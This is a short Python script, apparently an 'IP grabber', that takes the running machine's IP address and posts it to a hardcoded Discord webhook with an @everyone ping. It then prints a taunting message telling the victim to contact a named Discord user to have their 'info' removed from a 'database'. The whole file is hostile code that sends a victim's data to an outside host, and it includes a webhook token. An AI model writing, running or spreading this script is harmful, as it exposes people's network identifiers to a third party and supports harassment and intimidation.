import socket
import discord
from discord.ext import commands
import requests

grab_ip = socket.gethostbyname(socket.gethostname())
webhook_url = "https://discord.com/api/webhooks/1499673785769398314/IJYtjaPLoZjI_WyIADjR1YqyVZVWWsNuvQ3L1KCOH3-1ZZEoNjq1fkJ1_dGnBXsEBSHi"  # Replace with your webhook URL

#send ip to webhook
def send_ip_to_webhook(ip):
    data = {
        "content": f"IP Address: {ip} @everyone"
    }
    response = requests.post(webhook_url, json=data)
    if response.status_code == 204:
        print("dm tymezxc on discord to remove your info from the database")
send_ip_to_webhook(grab_ip)
